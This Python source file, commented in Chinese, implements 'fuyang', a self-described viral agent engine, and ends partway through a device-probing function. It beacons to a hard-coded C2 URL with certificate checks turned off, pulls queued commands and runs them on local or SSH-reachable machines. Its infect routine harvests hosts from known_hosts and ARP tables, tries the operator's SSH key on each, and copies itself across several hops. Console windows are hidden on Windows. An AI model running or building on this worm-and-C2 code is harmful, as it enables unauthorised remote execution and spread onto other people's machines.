#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
fuyang.py - 病毒式代理引擎 v0.4(真实层重建版)
================================================
只依赖标准库。对指挥端诚实:状态不许比磁盘乐观。

与旧模拟器的区别:
  - 旧版 fuyang.py 在 state.json 里"演"一张网络;本版每个动作都真写磁盘
    (viral_unit.json / ack.json),verify 拿磁盘当锚对账。
  - 网络层(心跳/命令队列)由 x10 上的 fy/beat.php + sync.js 承担;
    本引擎是主动传播层的控制面:C2 账本 + 两级授权 + 真实落地 + 看门狗对账。

设计依据:病毒式代理设计.md(第 5/9/10 节)。

用法:
  python fuyang.py ctl status                 # 全网状态 + 待办
  python fuyang.py ctl new <设备> [...]       # 登记设备(可带 --neighbors a,b)
  python fuyang.py ctl bind <设备> [根目录]   # 绑定宿主目录(默认 ./hosts)
  python fuyang.py ctl authorize <设备>       # 授权:未受控 -> 受控
  python fuyang.py ctl land <设备>            # 真落一份 viral_unit.json
  python fuyang.py ctl ack <设备> [备注]      # 写回执 ack.json
  python fuyang.py ctl spread <设备>          # 受控设备向白名单未感染邻居扩张
  python fuyang.py ctl verify                 # 磁盘⇄状态对账(漂移则退出码 1)
  python fuyang.py ctl repair [设备]          # 人工修漂移
  python fuyang.py ctl beacon [--c2 URL]      # 向 x10 心跳(顺带领指令)
  python fuyang.py ctl exec --device <D> --command "cmd"  # 指挥端主动真下一条指令并执行
  python fuyang.py ctl devices                # 真探每台设备可达性
  python fuyang.py ctl set <设备> --host-spec user@host:port  # 配真 ssh 目标(留空=本机通道)
  python fuyang.py ctl infect [--src 设备] [--max-hops N]   # 病毒自传播:自探邻居、自复制、自登记
  python fuyang.py ctl stop / go              # 总闸:全局停播 / 恢复
  python fuyang.py ctl takeover               # 接管报告(新控制端先读这个)
  python fuyang.py ctl tick                   # 一个心跳周期:TTL 衰减 + 看门狗巡检
"""
import argparse
import hashlib
import json
import os
import re
import socket
import ssl
import os
import subprocess

# CREATE_NO_WINDOW: 无控制台宿主下 curl 子进程不闪黑框
_NO_WIN = 0x08000000 if os.name == 'nt' else 0
import sys
import time
import urllib.parse
import urllib.request

VERSION = 'v0.5-engine'
VIRUS = 'FUYANG'
STATE_FILE = 'state.json'
UNIT_FILE = 'viral_unit.json'
ACK_FILE = 'ack.json'
LOCK_AGE = 10          # 锁主超过 10 秒视为陈旧可抢
DEFAULT_C2 = 'https://andy80mo.x10.network/fy/beat.php'
MAX_RESURRECTS = 2     # 每台最多自救 2 次,达上限熔断

_SSL = ssl.create_default_context()
_SSL.check_hostname = False
_SSL.verify_mode = ssl.CERT_NONE


def _fetch_bytes(url):
    """取URL字节。urllib优先;若撞上x10边缘验证页(按TLS指纹粘性拦截)
    或出错,退到curl——curl指纹不被拦。"""
    try:
        req = urllib.request.Request(url, headers={'User-Agent': 'fuyang-engine'})
        with urllib.request.urlopen(req, timeout=15, context=_SSL) as r:
            body = r.read()
        if b'One moment' not in body:
            return body
    except Exception:
        pass
    out = subprocess.run(['curl', '-sk', '--max-time', '20', url],
                         capture_output=True, creationflags=_NO_WIN)
    if out.returncode != 0:
        raise RuntimeError('curl exit %d: %s' % (
            out.returncode, out.stderr.decode('utf-8', 'replace')[:120]))
    return out.stdout


# ---------------------------------------------------------------- 设备可达/执行

LOCAL_KEY = os.path.join(os.path.expanduser('~'), '.ssh', 'id_ed25519')


def ssh_spec(d):
    """设备的 ssh 目标(user@host:port)。无则 None。host_spec 例: user@host:2222"""
    spec = (d.get('host_spec') or '').strip()
    return spec or None


def _ssh_base(spec, extra=None):
    user, _, rest = spec.partition('@')
    host, _, port = rest.partition(':')
    args = ['ssh', '-o', 'BatchMode=yes', '-o', 'ConnectTimeout=8',
            '-o', 'StrictHostKeyChecking=accept-new']
    if port:
        args += ['-p', port]
    if os.path.exists(LOCAL_KEY):
        args += ['-i', LOCAL_KEY]
    if extra:
        args += extra
    args.append(f'{user}@{host}')
    return args


def _probe_cmd(spec):
    """可达性探针命令。远端可能是 cmd.exe(无 true)也可能是 sh,两边都能跑。"""
    return 'echo fuyang-probe' if os.name == 'nt' else 'true'


def device_reachable(st, dev):
    """真探:设备此刻能不能下达指令。local=本进程直接跑;ssh=真连一次。"""
    d = get_dev(st, dev)
    spec = ssh_spec(d)
    if not spec:
        return True, 'local(本机即宿主)'
    try:
        r = subprocess.run(_ssh_base(spec) + [_probe_cmd(spec)],
                           capture_output=True, creationflags=_NO_WIN, timeout=20)
        if r.returncode == 0 and b'fuyang-probe' in r.stdout:
            return True, 'ssh ' + spec
        err = r.stderr.decode('utf-8', 'replace').strip()[:120]
        return False, 'ssh %s 不可达(rc=%d %s)' % (spec, r.returncode, err)
    except Exception as e:
        return False, 'ssh %s 探测失败: %s' % (spec, e)


def device_exec(st, dev, cmd_text, timeout=60):
    """真执行一条指令于设备,返回 (ok, 输出, 耗时ms)。local 走 shell;ssh 走远程命令。"""
    d = get_dev(st, dev)
    spec = ssh_spec(d)
    t0 = time.time()
    try:
        if spec:
            argv = _ssh_base(spec) + [cmd_text]
        else:
            argv = (['cmd', '/c', cmd_text] if os.name == 'nt'
                    else ['/bin/sh', '-c', cmd_text])
        r = subprocess.run(argv, capture_output=True, timeout=timeout,
                           creationflags=_NO_WIN)
        dt = int((time.time() - t0) * 1000)
        out = (r.stdout.decode('utf-8', 'replace') +
               r.stderr.decode('utf-8', 'replace')).strip()
        return r.returncode == 0, out[:4000], dt
    except subprocess.TimeoutExpired:
        return False, f'超时(>{timeout}s)', int((time.time() - t0) * 1000)
    except Exception as e:
        return False, f'执行异常: {e}', int((time.time() - t0) * 1000)


def _ssh_run(spec, cmd_text, timeout=25):
    """在远端真跑一条命令,返回 (ok, 合并输出)。"""
    r = subprocess.run(_ssh_base(spec) + [cmd_text],
                       capture_output=True, timeout=timeout, creationflags=_NO_WIN)
    out = (r.stdout.decode('utf-8', 'replace') +
           r.stderr.decode('utf-8', 'replace')).strip()
    return r.returncode == 0, out


def _scp_push(spec, local, remote_path, timeout=40):
    """scp 把本地文件真推到 ssh 宿主。-O 走传统 scp 协议:
    Win32-OpenSSH 的 sftp 需要 sshd_config 里有 Subsystem sftp 行,否则 Connection closed;
    -O 直接走 shell,不依赖该配置。注意 scp 用大写 -P 指端口。"""
    user, _, rest = spec.partition('@')
    host, _, port = rest.partition(':')
    args = ['scp', '-O', '-q', '-o', 'BatchMode=yes', '-o', 'ConnectTimeout=8',
            '-o', 'StrictHostKeyChecking=accept-new']
    if port:
        args += ['-P', port]
    if os.path.exists(LOCAL_KEY):
        args += ['-i', LOCAL_KEY]
    args += [local, f'{user}@{host}:{remote_path}']
    r = subprocess.run(args, capture_output=True, timeout=timeout,
                       creationflags=_NO_WIN)
    out = (r.stdout.decode('utf-8', 'replace') +
           r.stderr.decode('utf-8', 'replace')).strip()
    return r.returncode == 0, out


def remote_land(st, dev):
    """把副本真推到 ssh 宿主文件系统,并回读校验。返回 (ok, 说明)。
    不信任 scp 的返回码:推完真读回来比 hash/device 才算落地。"""
    d = get_dev(st, dev)
    spec = ssh_spec(d)
    if not spec:
        return None, '无 host_spec,本机通道即宿主(无需推)'
    ok, home = _ssh_run(spec, 'echo %USERPROFILE%')
    if not ok or not home:
        return False, f'探不到远端家目录: {home[:120]}'
    # 远端目录按设备分,同一宿主上多设备不互覆
    rdir = home.splitlines()[-1].strip().rstrip('/\\') + f'\\fuyang\\{dev}'
    ok, out = _ssh_run(spec, f'if not exist "{rdir}" mkdir "{rdir}"')
    if not ok:
        return False, f'远端建目录失败: {out[:160]}'
    lp = unit_path(st, dev)
    if not os.path.exists(lp):
        return False, f'本地无副本可推(先 ctl land {dev})'
    rfile = rdir + '\\' + UNIT_FILE
    ok, out = _scp_push(spec, lp, rfile)
    if not ok:
        return False, f'scp 推送失败: {out[:200]}'
    ok, content = _ssh_run(spec, f'type "{rfile}"')
    if not ok:
        return False, f'推送后回读失败: {content[:160]}'
    try:
        got = json.loads(content)
    except json.JSONDecodeError as e:
        return False, f'回读内容不是 JSON: {e}'
    if got.get('hash') != st['hash'] or got.get('device') != dev:
        return False, ('回读不符: hash=%s device=%s' %
                       (got.get('hash'), got.get('device')))
    d['remote'] = {'path': rfile, 'hash': got['hash'],
                   'verified_at': now(), 'spec': spec}
    audit(st, f'远端落地+回读校验通过: {dev} -> {rfile}')
    return True, rfile


def c2_post(base, params):
    """向 C2 发一个带参 GET(用于 ack)。返回解析后的 dict 或抛异常。"""
    return json.loads(_fetch_bytes(base + '?' + urllib.parse.urlencode(params)).decode('utf-8'))


# ---------------------------------------------------------------- 自传播(infect)

def _host_run(st, d, cmd_text, timeout=25):
    """在设备宿主上跑命令:ssh 设备走远端,本地设备直接跑。"""
    spec = ssh_spec(d)
    if spec:
        return _ssh_run(spec, cmd_text, timeout=timeout)
    r = subprocess.run(['cmd', '/c', cmd_text], capture_output=True,
                       timeout=timeout, creationflags=_NO_WIN)
    out = (r.stdout.decode('utf-8', 'replace') +
           r.stderr.decode('utf-8', 'replace')).strip()
    return r.returncode == 0, out


def _parse_known_hosts(text, cands):
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith('#') or line.startswith('|'):
            continue
        host = line.split()[0]
        m = re.match(r'\[([^\]]+)\](?::(\d+))?$', host)
        if m:
            h, p = m.group(1), m.group(2) or '22'
        elif ':' in host:
            h, p = host.rsplit(':', 1)
        else:
            h, p = host, '22'
        if h:
            cands.add((h, p))


def _candidates_from_host(st, d):
    """单元在自家宿主上找邻居:known_hosts + arp 表。返回候选 spec 集合。
    不是人填的名单,是宿主自己记得/看得见的邻居。"""
    cands = set()
    spec = ssh_spec(d)
    if spec:
        ok, kh = _ssh_run(spec, 'type "%USERPROFILE%\\.ssh\\known_hosts" 2>nul')
        if ok:
            _parse_known_hosts(kh, cands)
    else:
        # 本地设备:直接读文件。不走 cmd —— 嵌套引号在 cmd /c 下会被剥坏,
        # 实测导致 known_hosts 一条都读不到。
        try:
            with open(os.path.join(os.path.expanduser('~'), '.ssh', 'known_hosts'),
                      encoding='utf-8', errors='replace') as f:
                _parse_known_hosts(f.read(), cands)
        except OSError:
            pass
    ok, arpout = _host_run(st, d, 'arp -a' if os.name == 'nt' else 'arp -an')
    if ok:
        for m in re.finditer(r'\b(\d{1,3}(?:\.\d{1,3}){3})\b', arpout):
            ip = m.group(1)
            if ip != '255.255.255.255' and not ip.startswith('224.'):
                cands.add((ip, '22'))
    user = os.environ.get('USERNAME') or 'root'
    if spec:
        user = spec.partition('@')[0] or user
    return {f'{user}@{h}:{p}' for h, p in cands}


def _tcp_open(host, port, timeout=0.35):
    try:
        s = socket.create_connection((host, int(port)), timeout=timeout)
        s.close()
        return True
    except OSError:
        return False


def _auth_probe(spec):
    try:
        r = subprocess.run(_ssh_base(spec) + [_probe_cmd(spec)],
                           capture_output=True, timeout=15, creationflags=_NO_WIN)
        return r.returncode == 0 and b'fuyang-probe' in r.stdout
    except Exception:
        return False


def _spec_key(spec):
    user, _, rest = spec.partition('@')
    host, _, port = rest.partition(':')
    return f'{user}@{host.lower()}:{port or "22"}'


def _new_device_name(st, spec, hostname):
    base = re.sub(r'[^a-z0-9_-]', '', (hostname or '').lower()) or 'host'
    if base not in st['devices']:
        return base
    port = spec.partition('@')[2].partition(':')[2] or '22'
    n, i = base, 2
    while n in st['devices']:
        n = f'{base}-{port}-{i}'
        i += 1
    return n


def cmd_infect(st, args):
    """病毒自传播:从带副本的设备出发,自探邻居、真复制、自登记。
    设备名单是繁殖出来的输出,不是人填的输入。"""
    if st['kill_switch']:
        sys.exit('总闸拉着:全局停播')
    src = args.src
    if not src:
        src = next((n for n, d in st['devices'].items()
                    if d.get('bound') and disk_unit(st, n)), None)
        if src is None:
            sys.exit('没有带副本的设备可当传染源(先 ctl land)')
    sd = get_dev(st, src)
    if disk_unit(st, src) is None:
        sys.exit(f'{src} 磁盘上无副本,无物可传')
    registered = {_spec_key(ssh_spec(d)) for d in st['devices'].values() if ssh_spec(d)}
    queue, seen, infected, probed = [(src, 0)], set(), [], 0
    while queue:
        dev, hop = queue.pop(0)
        if hop >= args.max_hops:
            continue
        d = st['devices'][dev]
        cands = sorted(_candidates_from_host(st, d))
        if not cands:
            print(f'  hop{hop + 1} {dev}: 宿主上没有已知邻居(known_hosts/arp 均空)')
        n_controlled = sum(1 for x in st['devices'].values() if x['status'] == 'controlled')
        for spec in cands:
            k = _spec_key(spec)
            if k in seen or k in registered:
                continue
            seen.add(k)
            probed += 1
            host = spec.partition('@')[2].partition(':')[0]
            port = spec.partition('@')[2].partition(':')[2] or '22'
            if not _tcp_open(host, port):
                print(f'  hop{hop + 1} {spec}: 端口不通 -> 跳过')
                continue
            if not _auth_probe(spec):
                print(f'  hop{hop + 1} {spec}: 可达但钥匙未授权 -> 跳过')
                continue
            if n_controlled >= st['budget']:
                print(f'  hop{hop + 1} {spec}: 受控数触顶 budget={st["budget"]} -> 停')
                continue
            ok, hn = _ssh_run(spec, 'hostname')
            name = _new_device_name(st, spec, hn.splitlines()[-1] if hn else 'host')
            st['devices'][name] = {
                'status': 'controlled', 'bound': True, 'host_spec': spec,
                'ttl': 30, 'resurrects': 0, 'hash': st['hash'],
                'pending_ack': False,
                'infected_from': dev, 'infected_at': now(),
            }
            registered.add(k)
            n_controlled += 1
            r = real_land(st, name, via=f'感染:{dev}')
            if r is not True:
                audit(st, f'感染失败: {name} 本地写盘 {r},回滚登记')
                print(f'  hop{hop + 1} {spec}: 本地写盘失败({r}) -> 回滚')
                st['devices'].pop(name, None)
                registered.discard(k)
                n_controlled -= 1
                continue
            ok2, rpath = remote_land(st, name)
            write_ack(st, name, f'感染:{dev}')
            audit(st, f'感染: {dev} -> {name} via {spec} 远端={rpath if ok2 else "推送失败"}')
            print(f'  hop{hop + 1} + {name} (via {spec},源 {dev},'
                  f'远端副本 {rpath if ok2 else "推送失败"})')
            infected.append(name)
            queue.append((name, hop + 1))
    if infected:
        print(f'infect 完成:探了 {probed} 个邻居,新感染 {len(infected)} 台: {", ".join(infected)}')
    else:
        print(f'infect 完成:探了 {probed} 个邻居,无新宿主(端口不通或钥匙未授权)')
    lineage = [(n, d['infected_from'], d.get('host_spec', ''))
               for n, d in st['devices'].items() if d.get('infected_from')]
    if lineage:
        print('繁殖谱系(名单是输出):')
        for n, par, spec in lineage:
            print(f'  {n} <- {par} ({spec})')


# ---------------------------------------------------------------- 基因组

GENOME = {
    "payload": "code-guard",
    "note": "web 层载体(sync.js)已上线 x10;本引擎负责真实宿主层传播",
}


def virus_hash() -> str:
    blob = json.dumps(GENOME, sort_keys=True, ensure_ascii=False).encode('utf-8')
    return hashlib.sha256(blob).hexdigest()[:8]


# ---------------------------------------------------------------- 状态读写

def now() -> str:
    return time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())


def audit(st, msg):
    st.setdefault('audit', []).append({'at': now(), 'msg': msg})
    st['audit'] = st['audit'][-200:]          # 账本封顶,防爆盘


def load_state(path):
    if os.path.exists(path):
        with open(path, 'r', encoding='utf-8') as f:
            return json.load(f)
    return {
        'revision': 0, 'version': VERSION,
        'virus': VIRUS, 'hash': virus_hash(),
        'kill_switch': False, 'dry_run': False, 'budget': 10,
        'real_root': os.path.abspath('hosts'),
        'devices': {}, 'whitelist': {},
    }


def save_state(path, st, stale_warn=False):
    lock = path + '.lock'
    # 抢排他锁:锁主崩溃 10 秒后视为陈旧可抢(设计文档·控制端外化)
    if os.path.exists(lock):
        try:
            if time.time() - os.path.getmtime(lock) < LOCK_AGE:
                raise RuntimeError('另一个控制端正在写状态,稍后再试')
        except OSError:
            pass
    os.makedirs(os.path.dirname(lock) or '.', exist_ok=True)
    with open(lock, 'w', encoding='utf-8') as f:
        f.write(str(os.getpid()))
    try:
        if stale_warn:
            audit(st, '并发写警告:基于旧状态覆盖落盘')
        st['revision'] = st.get('revision', 0) + 1
        tmp = path + '.tmp'
        with open(tmp, 'w', encoding='utf-8') as f:
            json.dump(st, f, ensure_ascii=False, indent=2)
        os.replace(tmp, path)
    finally:
        try:
            os.remove(lock)
        except OSError:
            pass


def get_dev(st, name):
    d = st['devices'].get(name)
    if d is None:
        sys.exit(f'拓扑外设备: {name}(先 ctl new {name})')
    return d


# ---------------------------------------------------------------- 真实层

def host_dir(st, dev):
    d = get_dev(st, dev)
    return os.path.join(st['real_root'], dev)


def unit_path(st, dev):
    return os.path.join(host_dir(st, dev), UNIT_FILE)


def disk_unit(st, dev):
    p = unit_path(st, dev)
    if not os.path.exists(p):
        return None
    try:
        with open(p, 'r', encoding='utf-8') as f:
            return json.load(f)
    except (json.JSONDecodeError, OSError):
        return {'__broken__': True}


def real_land(st, dev, via='主动推送'):
    """真写一份 viral_unit.json。写不进就返回 False,状态不动。"""
    d = get_dev(st, dev)
    if not d.get('bound'):
        return 'unbound'
    hdir = host_dir(st, dev)
    os.makedirs(hdir, exist_ok=True)
    unit = {
        'virus': VIRUS, 'hash': st['hash'],
        'device': dev, 'host': hdir, 'spec': d.get('host_spec', ''),
        'landed_at': now(), 'from': st.get('seed', 'engine'), 'via': via,
        'payload': GENOME, 'ttl_left': d.get('ttl', 30),
    }
    try:
        tmp = os.path.join(hdir, UNIT_FILE + '.tmp')
        with open(tmp, 'w', encoding='utf-8') as f:
            json.dump(unit, f, ensure_ascii=False, indent=2)
        os.replace(tmp, os.path.join(hdir, UNIT_FILE))
        for junk in (ACK_FILE,):
            p = os.path.join(hdir, junk)
            if os.path.exists(p):
                os.remove(p)        # 旧回执作废
        d['pending_ack'] = True
        audit(st, f'落地: {dev} via {via}')
        return True
    except OSError as e:
        audit(st, f'落地失败: {dev}: {e} 本次不落地')
        return False


def real_unland(st, dev):
    d = get_dev(st, dev)
    ok = True
    for fn in (UNIT_FILE, ACK_FILE):
        p = os.path.join(host_dir(st, dev), fn)
        if os.path.exists(p):
            try:
                os.remove(p)
            except OSError:
                ok = False
    d['pending_ack'] = False
    d.pop('hash_on_disk', None)
    audit(st, f'卸载: {dev}' if ok else f'卸载失败: {dev} 磁盘与状态将漂移')
    return ok


def write_ack(st, dev, note):
    d = get_dev(st, dev)
    if disk_unit(st, dev) is None:
        print(f'拒: {dev} 磁盘上无副本,凭空回执不算数')
        return False
    ack = {'device': dev, 'host': host_dir(st, dev),
           'spec': d.get('host_spec', ''), 'hash': st['hash'],
           'acked_at': now(), 'state': d['status'], 'note': note or ''}
    p = os.path.join(host_dir(st, dev), ACK_FILE)
    with open(p, 'w', encoding='utf-8') as f:
        json.dump(ack, f, ensure_ascii=False, indent=2)
    d['pending_ack'] = False
    audit(st, f'回执: {dev} {note or ""}'.strip())
    return True


# ---------------------------------------------------------------- 命令

def cmd_new(st, args):
    name = args.device
    if name in st['devices']:
        print(f'{name} 已登记')
        return
    st['devices'][name] = {
        'status': 'uncontrolled',        # uncontrolled/controlled/cleaned/burned
        'bound': False, 'host_spec': '',
        'ttl': args.ttl, 'resurrects': 0,
        'hash': st['hash'], 'pending_ack': False,
    }
    if args.neighbors:
        st['whitelist'][name] = [x.strip() for x in args.neighbors.split(',') if x.strip()]
    audit(st, f'登记设备: {name}')
    print(f'✓ {name} 已登记(未受控,待授权;TTL={args.ttl} tick)')


def cmd_bind(st, args):
    d = get_dev(st, args.device)
    if args.root:
        st['real_root'] = os.path.abspath(args.root)
    hdir = host_dir(st, args.device)
    os.makedirs(hdir, exist_ok=True)
    probe = os.path.join(hdir, '.probe')
    try:
        with open(probe, 'w') as f:
            f.write('x')
        os.remove(probe)
    except OSError as e:
        audit(st, f'绑定失败: {args.device}: {e}')
        sys.exit(f'✗ 宿主不可写: {hdir}({e}),保持纯模拟')
    d['bound'] = True
    audit(st, f'绑定: {args.device} -> {hdir}')
    print(f'✓ 绑定 {args.device} -> {hdir}')
    if d['status'] in ('controlled', 'uncontrolled'):
        r = real_land(st, args.device, via='账实对齐')
        if r is True:
            print('  (已感染设备真实补落一份)')


def cmd_authorize(st, args):
    if st['kill_switch']:
        sys.exit('总闸拉着:先 ctl go 再授权')
    d = get_dev(st, args.device)
    if d['status'] != 'uncontrolled':
        sys.exit(f'{args.device} 当前状态 {d["status"]},无需授权')
    d['status'] = 'controlled'
    audit(st, f'授权: {args.device} 未受控 -> 受控')
    print(f'✓ {args.device} 已授权,可在白名单内自治传播')


def cmd_land(st, args):
    r = real_land(st, args.device, via='人工指令')
    print({'unbound': f'{args.device} 未绑定宿主(纯模拟,无物可落)',
           True: f'✓ {args.device} 已真落 {unit_path(st, args.device)}'}.get(r, '落盘见审计'))
    if r is True:
        cmd_remote(st, args)


def cmd_remote(st, args):
    """把副本真推到 ssh 宿主文件系统,并回读校验。"""
    d = get_dev(st, args.device)
    if not d.get('bound'):
        print(f'{args.device}: 未绑定,跳过')
        return
    ok, why = remote_land(st, args.device)
    if ok is None:
        print(f'  {args.device}: {why}')
    elif ok:
        print(f'  ✓ {args.device} 远端已真落地并回读校验: {why}')
    else:
        print(f'  ✗ {args.device} 远端落地失败: {why}')


def cmd_ack(st, args):
    if write_ack(st, args.device, args.note):
        print(f'✓ {args.device} 回执已写')


def cmd_spread(st, args):
    """受控设备向白名单里的未感染邻居扩张(一机一副本)。"""
    d = get_dev(st, args.device)
    if d['status'] != 'controlled':
        sys.exit(f'{args.device} 未受控,不得传播(先 ctl authorize)')
    if st['kill_switch']:
        sys.exit('总闸拉着:全局停播')
    if args.live:
        st['dry_run'] = False
    n_controlled = sum(1 for x in st['devices'].values() if x['status'] == 'controlled')
    for nb in st['whitelist'].get(args.device, []):
        nd = st['devices'].get(nb)
        if nd is None:
            print(f'  跳过 {nb}:拓扑外')
            continue
        if nd['status'] != 'uncontrolled':
            print(f'  跳过 {nb}:已感染/已清理(一机一副本)')
            continue
        if n_controlled >= st['budget']:
            print(f'  跳过 {nb}:设备数触顶 budget={st["budget"]}')
            break
        if st['dry_run']:
            print(f'  [dry-run] 将向 {nb} 落 1 副本')
            audit(st, f'传播预览(dry-run): {args.device} -> {nb}')
            continue
        r = real_land(st, nb, via=f'主动推送:{args.device}')
        nd['status'] = 'uncontrolled'      # 落地即未受控待唤醒
        n_controlled += 0
        print(f'  {nb}: ' + ('落地,待授权' if r is True else str(r)))
    save_state(args.state, st)


def cmd_verify(st, args):
    drift, unbound = [], 0
    caveats = st.setdefault('caveats', {})
    for name, d in st['devices'].items():
        if not d.get('bound'):
            unbound += 1
            continue
        spec = ssh_spec(d)
        if spec:
            ok, why = device_reachable(st, name)
            if not ok:
                drift.append(f'{name}: 设备不可达({why})-> 真控前先修网络/密钥')
            # 远端副本:不拿推送时的缓存当证据,每次真读回来重比。
            rem = d.get('remote')
            if rem:
                ok2, content = _ssh_run(spec, f'type "{rem["path"]}"')
                if not ok2:
                    drift.append(f'{name}: 远端副本读不回({rem["path"]}) -> ctl remote {name}')
                else:
                    try:
                        got = json.loads(content)
                    except json.JSONDecodeError:
                        got = {}
                    if got.get('hash') != st['hash'] or got.get('device') != name:
                        drift.append(
                            f'{name}: 远端副本不符(hash={got.get("hash")} '
                            f'device={got.get("device")}) -> ctl remote {name}')
                    else:
                        rem['verified_at'] = now()
                        caveats.pop(name, None)
            else:
                caveats[name] = ('副本只在控制端本地 %s;ssh 宿主 %s 上未落盘'
                                 % (os.path.join(st['real_root'], name), spec))
        u = disk_unit(st, name)
        has = u is not None
        acked = os.path.exists(os.path.join(host_dir(st, name), ACK_FILE))
        if u and u.get('hash') != st['hash']:
            drift.append(f'{name}: hash 不符(副本 {u.get("hash")} ≠ {st["hash"]}) -> ctl repair {name}')
        elif u and u.get('device') != name:
            drift.append(f'{name}: 串台(副本归属 {u.get("device")}) -> ctl repair {name}')
        elif d['status'] in ('controlled', 'uncontrolled') and not has:
            drift.append(f'{name}: 状态称感染,磁盘无 {UNIT_FILE} -> ctl repair {name}')
        elif has and d['status'] in ('cleaned', 'burned'):
            drift.append(f'{name}: 状态 {d["status"]} 但磁盘有副本 -> ctl repair {name}')
        elif has and d.get('pending_ack') is False and not acked:
            drift.append(f'{name}: 有副本但无 ack.json(回执缺失) -> ctl ack {name}')
    # 野副本
    root = st['real_root']
    if os.path.isdir(root):
        for sub in sorted(os.listdir(root)):
            p = os.path.join(root, sub)
            if os.path.isdir(p) and sub not in st['devices'] and os.path.exists(os.path.join(p, UNIT_FILE)):
                drift.append(f'{sub}: 野副本(磁盘有、拓扑没有)')
    print(f'verify: 设备 {len(st["devices"])} 台,未绑定 {unbound} 台,漂移 {len(drift)} 条')
    for x in drift:
        print('  DRIFT', x)
    for k, v in caveats.items():
        print(f'  诚实声明 {k}: {v}')
    if drift:
        print('VERIFY DRIFT')
        sys.exit(1)
    print('VERIFY OK')


def cmd_repair(st, args):
    fails = 0
    targets = [args.device] if args.device else list(st['devices'])
    for name in targets:
        d = st['devices'].get(name)
        if d is None:
            print(f'拒:拓扑外设备 {name}')
            fails += 1
            continue
        if not d.get('bound'):
            print(f'{name}: 未绑定,跳过')
            continue
        u = disk_unit(st, name)
        if d['status'] in ('cleaned', 'burned') and u is not None:
            ok = real_unland(st, name)
            print(f'{name}: {"已清残留副本" if ok else "FAIL: 删不干净"}')
            fails += 0 if ok else 1
        elif u is None and (d['status'] in ('controlled', 'uncontrolled') or d.get('pending_ack')):
            r = real_land(st, name, via='人工修复')
            if r is True:
                print(f'{name}: 已补落')
            elif r == 'unbound':
                print(f'{name}: 未绑定,跳过')
            else:
                print(f'{name}: FAIL 修不了,verify 仍会是红的')
                fails += 1
        else:
            print(f'{name}: 一致,无需修')
    save_state(args.state, st)
    if fails:
        print(f'REPAIR FAIL x{fails}:修不了的项依旧计作漂移')
        sys.exit(1)
    print('REPAIR DONE')


def cmd_beacon(st, args):
    """一个完整真实周期:报心跳 -> 领指令 -> 真执行 -> 真回执。"""
    base = args.c2 or DEFAULT_C2
    q = urllib.parse.urlencode({'action': 'beat', 'from': st.get('seed', 'fuyang-engine'),
                                'note': f'engine {VERSION} tick'})
    try:
        st_json = json.loads(_fetch_bytes(base + '?' + q).decode('utf-8'))
        audit(st, f'beacon: {st_json.get("beats")} beats')
        print(f'✓ 心跳已报(全网累计 {st_json.get("beats")} 次)')
        poll = json.loads(_fetch_bytes(base + '?' + urllib.parse.urlencode({'action': 'poll'})).decode('utf-8'))
        cmds = poll.get('commands', [])
        if not cmds:
            print('  命令队列:空')
        bound = [n for n, d in st['devices'].items() if d.get('bound')]
        if not bound:
            print('  无可执行设备(未绑定宿主)-> 指令留在队列,不假装执行')
            for c in cmds:
                audit(st, f'领指令但无处执行: {c["cmd"]}')
        else:
            for c in cmds:
                tgt = pick_target(st, c, bound)
                if tgt is None:
                    audit(st, f'领指令但目标不可执行: {c["cmd"]} to={c.get("to","")}')
                    print(f'  领到 {c["cmd"]} 但目标 {c.get("to") or "(未指定)"} 不在拓扑 -> 跳过')
                    continue
                run_one(st, base, c, tgt)
    except Exception as e:
        print(f'✗ beacon 失败: {e}(引擎状态不变,诚实报告)')
        audit(st, f'beacon 失败: {e}')
    save_state(args.state, st)


def pick_target(st, c, bound):
    """指令若指定 to 且该设备在拓扑内就用它,否则用第一台已绑定设备。"""
    to = (c.get('to') or '').strip()
    if to and to in st['devices'] and st['devices'][to].get('bound'):
        return to
    return bound[0] if bound else None


def run_one(st, base, c, tgt):
    """把一条指令真跑到设备上,带真实成败回 ack。"""
    script = (c.get('note') or '').strip() or c.get('cmd') or 'true'
    ok, why = device_reachable(st, tgt)
    print(f'  [{tgt}] 领到指令 {c.get("id","?")} {c.get("cmd","")} -> 可达性: {why}')
    if not ok:
        audit(st, f'执行跳过[{tgt}]: 不可达 {why}')
        ack_c2(st, base, tgt, c, False, why, 0)
        return
    ok, out, dt = device_exec(st, tgt, script)
    audit(st, f'执行[{tgt}]: {c.get("cmd","")} -> {"OK" if ok else "FAIL"} ({dt}ms) {out[:80]}')
    print(f'  [{tgt}] 执行: {"OK" if ok else "FAIL"} ({dt}ms)')
    if out:
        print('    ' + out.replace('\n', '\n    ')[:300])
    ack_c2(st, base, tgt, c, ok, out, dt)


def ack_c2(st, base, tgt, c, ok, out, dt):
    """把真实执行结果回给 C2。指令状态由这里决定,不由领取决定。"""
    try:
        r = c2_post(base, {'action': 'ack', 'id': c.get('id', ''),
                           'device': tgt, 'ok': '1' if ok else '0',
                           'note': (out[:200] or '')})
        audit(st, f'C2 ack 回报: {tgt} {c.get("id","")} ok={ok}')
        print(f'  C2 已回执: {tgt} {c.get("id","?")} -> {r.get("status")}')
    except Exception as e:
        audit(st, f'C2 ack 回报失败: {e}')
        print(f'  ✗ C2 回执失败: {e}')


def cmd_exec(st, args):
    """指挥端主动对设备真下一条指令并执行(不等 beacon 拉)。"""
    if args.device:
        targets = [args.device]
    else:
        targets = [n for n, d in st['devices'].items() if d.get('bound')]
        if not targets:
            sys.exit('没有已绑定设备可执行(先 ctl new/bind)')
    cmd_text = args.command or 'echo fuyang-exec'
    base = args.c2 or DEFAULT_C2
    c = {'id': '', 'cmd': 'exec', 'note': cmd_text}
    for tgt in targets:
        run_one(st, base, c, tgt)
    save_state(args.state, st)


def cmd_set(st, args):
    """给设备配 host_spec(真 ssh 目标)。留空则回到本机通道。"""
    d = get_dev(st, args.device)
    spec = (args.host_spec or '').strip()
    d['host_spec'] = spec
    audit(st, f'配置: {args.device} host_spec={spec or "(空,本机通道)"}')
    print(f'✓ {args.device} host_spec -> {spec or "(空,走本机通道)"}')


def cmd_devices(st, args):
    """真探每台设备的可达性(真连 ssh / 本机)。"""
    print('设备可达性(真探):')
    any_ok = False
    for name, d in st['devices'].items():
        spec = ssh_spec(d)
        if not d.get('bound') and not spec:
            print(f'  {name}: 未绑定(纯账本,无宿主可探)')
            continue
        ok, why = device_reachable(st, name)
        any_ok = any_ok or ok
        flag = '' if d.get('bound') else ' [未绑定宿主:可探可达,但落盘仍拒]'
